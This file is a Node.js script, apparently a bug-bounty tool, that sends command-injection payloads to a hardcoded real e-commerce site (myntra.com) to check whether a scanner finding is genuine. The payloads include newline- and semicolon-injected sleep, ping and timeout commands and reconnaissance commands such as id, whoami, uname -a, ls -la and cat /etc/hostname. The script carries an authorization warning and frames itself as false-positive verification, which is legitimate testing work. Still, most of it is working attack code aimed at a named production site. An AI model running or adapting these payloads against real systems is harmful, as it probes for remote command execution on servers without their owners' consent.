/**
 * BugHunter Pro v4.0 — Command Injection Verification Script
 * 
 * IMPORTANT: Only run this against targets you have EXPLICIT AUTHORIZATION to test.
 * Unauthorized penetration testing is illegal. If you found this via a bug bounty
 * program, ensure your testing stays within scope.
 * 
 * This script performs 5 escalating verification tests to distinguish:
 *   - FALSE POSITIVE: Parameter value reflected/echoed in HTML/JSON (most common)
 *   - TRUE POSITIVE: Actual OS command execution
 */

const axios = require('axios');
const { URL } = require('url');

const TARGET = 'https://www.myntra.com/';
const PARAM = 'p';
const TIMEOUT = 15000;

const COLORS = {
    red: '\x1b[31m',
    green: '\x1b[32m',
    yellow: '\x1b[33m',
    cyan: '\x1b[36m',
    magenta: '\x1b[35m',
    bold: '\x1b[1m',
    dim: '\x1b[2m',
    reset: '\x1b[0m'
};

function log(color, label, msg) {
    console.log(`${COLORS[color]}[${label}]${COLORS.reset} ${msg}`);
}

function banner() {
    console.log(`\n${COLORS.bold}${COLORS.red}╔══════════════════════════════════════════════════════════╗`);
    console.log(`║   BugHunter Pro v4.0 — CMDi Verification Engine         ║`);
    console.log(`╚══════════════════════════════════════════════════════════╝${COLORS.reset}\n`);
    console.log(`${COLORS.dim}Target: ${TARGET}`);
    console.log(`Parameter: ${PARAM}`);
    console.log(`Date: ${new Date().toISOString()}${COLORS.reset}\n`);
}

async function makeRequest(url, label) {
    const start = Date.now();
    try {
        const resp = await axios.get(url, {
            timeout: TIMEOUT,
            maxRedirects: 5,
            validateStatus: () => true,
            headers: {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            }
        });
        const elapsed = Date.now() - start;
        const body = typeof resp.data === 'string' ? resp.data : JSON.stringify(resp.data);
        return { status: resp.status, body, elapsed, headers: resp.headers, error: null };
    } catch (err) {
        return { status: 0, body: '', elapsed: Date.now() - start, headers: {}, error: err.message };
    }
}

// ═══════════════════════════════════════════════════════════
// TEST 1: Baseline — Normal request to understand response
// ═══════════════════════════════════════════════════════════
async function test1_baseline() {
    log('cyan', 'TEST 1', `${COLORS.bold}BASELINE — Normal request (no injection)${COLORS.reset}`);
    
    const url = new URL(TARGET);
    url.searchParams.set(PARAM, 'normalvalue123');
    
    const res = await makeRequest(url.toString(), 'baseline');
    
    log('dim', 'INFO', `Status: ${res.status} | Size: ${res.body.length} bytes | Time: ${res.elapsed}ms`);
    
    // Check if the NORMAL value is reflected
    const reflected = res.body.includes('normalvalue123');
    if (reflected) {
        log('yellow', 'REFLECTED', `The parameter value "normalvalue123" appears in the response body!`);
        log('yellow', '⚠ NOTE', `This means the app REFLECTS parameter values — high false positive risk!`);
        
        // Find where it's reflected
        const idx = res.body.indexOf('normalvalue123');
        const context = res.body.substring(Math.max(0, idx - 100), idx + 130);
        log('dim', 'CONTEXT', `...${context.replace(/\n/g, '\\n').substring(0, 200)}...`);
    } else {
        log('green', 'OK', 'Parameter value NOT reflected in response — reflection FP unlikely');
    }
    
    return { reflected, bodyLength: res.body.length, elapsed: res.elapsed, status: res.status };
}

// ═══════════════════════════════════════════════════════════
// TEST 2: Replay scanner's exact payload — Newline echo
// ═══════════════════════════════════════════════════════════
async function test2_replayPayload() {
    log('cyan', 'TEST 2', `${COLORS.bold}REPLAY — Scanner's exact payload (%0a echo marker)${COLORS.reset}`);
    
    const marker = 'bughunter7probe7cmd';
    const url = new URL(TARGET);
    url.searchParams.set(PARAM, `\x0a echo ${marker}`);
    
    const res = await makeRequest(url.toString(), 'replay');
    
    log('dim', 'INFO', `Status: ${res.status} | Size: ${res.body.length} bytes | Time: ${res.elapsed}ms`);
    
    const found = res.body.includes(marker);
    if (found) {
        log('red', 'FOUND', `Marker "${marker}" PRESENT in response!`);
        
        // Critical: WHERE is the marker? In HTML? In JSON? In raw output?
        const idx = res.body.indexOf(marker);
        const context = res.body.substring(Math.max(0, idx - 200), idx + 250);
        log('dim', 'CONTEXT', `\n${'─'.repeat(60)}`);
        console.log(context);
        log('dim', '', `${'─'.repeat(60)}`);
        
        // Check if it looks like HTML reflection vs command output
        const before = res.body.substring(Math.max(0, idx - 50), idx);
        const isInHtml = /<[^>]*$/.test(before) || before.includes('"') || before.includes("'");
        const isInJson = before.includes(':') && (before.includes('"') || before.includes('{'));
        
        if (isInHtml) {
            log('yellow', 'LIKELY FP', 'Marker appears inside HTML markup — probably reflection, not execution');
        } else if (isInJson) {
            log('yellow', 'LIKELY FP', 'Marker appears inside JSON data — probably reflection, not execution');
        } else {
            log('red', '⚠ SUSPICIOUS', 'Marker appears in unexpected context — could be real!');
        }
    } else {
        log('green', 'NOT FOUND', 'Marker NOT in response — original finding may have been transient or cached');
    }
    
    return { found };
}

// ═══════════════════════════════════════════════════════════
// TEST 3: Canary Test — Use unique random string WITHOUT cmd
// If reflected, confirms it's just parameter reflection (FP)
// ═══════════════════════════════════════════════════════════
async function test3_canaryReflection() {
    log('cyan', 'TEST 3', `${COLORS.bold}CANARY — Random string WITHOUT any command syntax${COLORS.reset}`);
    
    const canary = `xyzcanary${Math.random().toString(36).slice(2, 10)}`;
    const url = new URL(TARGET);
    url.searchParams.set(PARAM, canary);
    
    const res = await makeRequest(url.toString(), 'canary');
    
    log('dim', 'INFO', `Status: ${res.status} | Size: ${res.body.length} bytes | Time: ${res.elapsed}ms`);
    log('dim', 'INFO', `Canary string: ${canary}`);
    
    const reflected = res.body.includes(canary);
    if (reflected) {
        log('yellow', 'REFLECTED', `Canary "${canary}" is reflected in the response!`);
        log('yellow', 'VERDICT', `${COLORS.bold}Parameter values are REFLECTED — the original finding is almost certainly a FALSE POSITIVE.${COLORS.reset}`);
        log('yellow', '', 'The scanner found its marker because the app echoes ALL input, not because a command ran.');
        
        const idx = res.body.indexOf(canary);
        const context = res.body.substring(Math.max(0, idx - 100), idx + 130);
        log('dim', 'CONTEXT', `...${context.replace(/\n/g, '\\n').substring(0, 200)}...`);
    } else {
        log('green', 'NOT REFLECTED', 'Canary NOT reflected. If Test 2 found the marker, it\'s MORE likely real.');
    }
    
    return { reflected, canary };
}

// ═══════════════════════════════════════════════════════════
// TEST 4: Blind verification — Time-based confirmation
// If the server actually executes commands, sleep should delay
// ═══════════════════════════════════════════════════════════
async function test4_timeBased() {
    log('cyan', 'TEST 4', `${COLORS.bold}TIME-BASED — Sleep/ping delay verification${COLORS.reset}`);
    
    const payloads = [
        { payload: `%0a sleep 5`, name: 'newline+sleep (Unix)', expectDelay: 5000 },
        { payload: `; sleep 5`, name: 'semicolon+sleep (Unix)', expectDelay: 5000 },
        { payload: `| ping -c 5 127.0.0.1`, name: 'pipe+ping (Unix)', expectDelay: 4000 },
        { payload: `%0a timeout /t 5 /nobreak`, name: 'newline+timeout (Win)', expectDelay: 5000 },
    ];
    
    // First get baseline timing
    const baseUrl = new URL(TARGET);
    baseUrl.searchParams.set(PARAM, 'timingbaseline');
    const baseRes = await makeRequest(baseUrl.toString(), 'timing-baseline');
    const baseTime = baseRes.elapsed;
    log('dim', 'BASELINE', `Normal response time: ${baseTime}ms`);
    
    const timingResults = [];
    
    for (const { payload, name, expectDelay } of payloads) {
        const url = new URL(TARGET);
        url.searchParams.set(PARAM, payload);
        
        log('dim', 'TESTING', `${name}: ${PARAM}=${payload}`);
        const res = await makeRequest(url.toString(), name);
        
        const delta = res.elapsed - baseTime;
        const suspicious = delta > (expectDelay * 0.7); // 70% of expected delay
        
        if (suspicious) {
            log('red', 'DELAYED', `${res.elapsed}ms (delta: +${delta}ms) — ${COLORS.bold}SUSPICIOUS DELAY!${COLORS.reset}`);
        } else {
            log('green', 'NORMAL', `${res.elapsed}ms (delta: +${delta}ms) — no significant delay`);
        }
        
        timingResults.push({ name, elapsed: res.elapsed, delta, suspicious });
    }
    
    const anySuspicious = timingResults.some(t => t.suspicious);
    if (anySuspicious) {
        log('red', '⚠ ALERT', 'Time delays detected — strengthens CMDi hypothesis!');
    } else {
        log('green', 'OK', 'No suspicious delays — time-based CMDi NOT confirmed');
    }
    
    return { baseTime, timingResults, anySuspicious };
}

// ═══════════════════════════════════════════════════════════
// TEST 5: Unique output test — Command with predictable 
//         output that WOULDN'T exist in normal reflection
// ═══════════════════════════════════════════════════════════
async function test5_uniqueOutput() {
    log('cyan', 'TEST 5', `${COLORS.bold}UNIQUE OUTPUT — Commands producing non-reflectable output${COLORS.reset}`);
    
    const tests = [
        { payload: '%0a id', name: 'id command', signatures: ['uid=', 'gid=', 'groups='] },
        { payload: '%0a cat /etc/hostname', name: 'hostname file', signatures: [] }, // unknown output
        { payload: '%0a uname -a', name: 'uname', signatures: ['Linux', 'GNU', 'x86_64', 'Darwin'] },
        { payload: '%0a pwd', name: 'pwd', signatures: ['/var/', '/home/', '/opt/', '/srv/', '/app/'] },
        { payload: '%0a ls -la', name: 'ls -la', signatures: ['drwx', 'total ', '-rw-'] },
        { payload: '%0a whoami', name: 'whoami', signatures: ['www-data', 'node', 'root', 'nginx', 'apache'] },
    ];
    
    // Get baseline body to compare against
    const baseUrl = new URL(TARGET);
    baseUrl.searchParams.set(PARAM, 'baselinecheck');
    const baseRes = await makeRequest(baseUrl.toString(), 'output-baseline');
    
    for (const { payload, name, signatures } of tests) {
        const url = new URL(TARGET);
        url.searchParams.set(PARAM, payload);
        
        log('dim', 'TESTING', `${name}: ${PARAM}=${payload}`);
        const res = await makeRequest(url.toString(), name);
        
        // Check for unique command output signatures
        let foundSigs = [];
        for (const sig of signatures) {
            if (res.body.includes(sig) && !baseRes.body.includes(sig)) {
                foundSigs.push(sig);
            }
        }
        
        if (foundSigs.length > 0) {
            log('red', 'CRITICAL', `${COLORS.bold}Found command output signatures: ${foundSigs.join(', ')}${COLORS.reset}`);
            
            // Try to extract the relevant output
            for (const sig of foundSigs) {
                const idx = res.body.indexOf(sig);
                const context = res.body.substring(Math.max(0, idx - 50), Math.min(res.body.length, idx + 100));
                log('red', 'OUTPUT', context.replace(/\n/g, '\\n'));
            }
        } else {
            log('green', 'CLEAN', `No command output detected for ${name}`);
        }
        
        // Also check for new content not in baseline
        const sizeDiff = res.body.length - baseRes.body.length;
        if (Math.abs(sizeDiff) > 500) {
            log('yellow', 'SIZE', `Response size differs by ${sizeDiff} bytes from baseline`);
        }
    }
}

// ═══════════════════════════════════════════════════════════
// MAIN — Run all tests and produce verdict
// ═══════════════════════════════════════════════════════════
async function main() {
    banner();
    
    console.log(`${COLORS.bold}━━━ PHASE 1: BASELINE ━━━${COLORS.reset}\n`);
    const t1 = await test1_baseline();
    
    console.log(`\n${COLORS.bold}━━━ PHASE 2: REPLAY ORIGINAL PAYLOAD ━━━${COLORS.reset}\n`);
    const t2 = await test2_replayPayload();
    
    console.log(`\n${COLORS.bold}━━━ PHASE 3: CANARY REFLECTION TEST ━━━${COLORS.reset}\n`);
    const t3 = await test3_canaryReflection();
    
    console.log(`\n${COLORS.bold}━━━ PHASE 4: TIME-BASED VERIFICATION ━━━${COLORS.reset}\n`);
    const t4 = await test4_timeBased();
    
    console.log(`\n${COLORS.bold}━━━ PHASE 5: UNIQUE OUTPUT ANALYSIS ━━━${COLORS.reset}\n`);
    await test5_uniqueOutput();
    
    // ═══════════════════════════════════════════════════════
    // FINAL VERDICT
    // ═══════════════════════════════════════════════════════
    console.log(`\n${COLORS.bold}${'═'.repeat(60)}${COLORS.reset}`);
    console.log(`${COLORS.bold}   FINAL VERDICT${COLORS.reset}`);
    console.log(`${COLORS.bold}${'═'.repeat(60)}${COLORS.reset}\n`);
    
    if (t3.reflected) {
        // The canary was reflected — FP is highly likely
        if (!t4.anySuspicious) {
            log('green', 'FALSE POSITIVE', `${COLORS.bold}The command injection finding is a FALSE POSITIVE.${COLORS.reset}`);
            console.log(`\n  Reason: The application reflects ALL parameter values back in the response.`);
            console.log(`  The scanner's marker appeared because the app echoed the input string,`);
            console.log(`  NOT because a shell command was executed.`);
            console.log(`\n  Evidence:`);
            console.log(`    ✓ Normal values are reflected (Test 1)`);
            console.log(`    ✓ Random canary string was reflected without any command syntax (Test 3)`);
            console.log(`    ✗ No timing anomalies detected (Test 4)`);
            console.log(`\n  ${COLORS.yellow}However, the parameter reflection itself may indicate XSS risk!${COLORS.reset}`);
        } else {
            log('yellow', 'INCONCLUSIVE', `${COLORS.bold}Reflection detected BUT timing anomalies present.${COLORS.reset}`);
            console.log(`\n  The canary test shows reflection, but time-based tests showed delays.`);
            console.log(`  This needs deeper manual investigation.`);
            console.log(`  Consider: network jitter, WAF throttling, or actual command execution.`);
        }
    } else if (t2.found && !t3.reflected) {
        // Marker found but canary NOT reflected — this is suspicious
        if (t4.anySuspicious) {
            log('red', 'LIKELY VULNERABLE', `${COLORS.bold}COMMAND INJECTION APPEARS CONFIRMED!${COLORS.reset}`);
            console.log(`\n  Evidence:`);
            console.log(`    ✓ Scanner's marker found in response (Test 2)`);
            console.log(`    ✓ Random canary NOT reflected — not simple echo (Test 3)`);
            console.log(`    ✓ Time-based delays detected (Test 4)`);
            console.log(`\n  ${COLORS.red}${COLORS.bold}CRITICAL: Report this immediately through responsible disclosure!${COLORS.reset}`);
        } else {
            log('yellow', 'SUSPICIOUS', `Marker found but no timing confirmation. Needs manual review.`);
        }
    } else {
        log('green', 'NOT CONFIRMED', 'Could not reproduce the original finding.');
        console.log(`\n  The original detection may have been a transient false positive,`);
        console.log(`  or WAF/CDN caching has changed the behavior.`);
    }
    
    console.log(`\n${COLORS.dim}Completed at ${new Date().toISOString()}${COLORS.reset}\n`);
}

main().catch(err => {
    log('red', 'ERROR', err.message);
    process.exit(1);
});
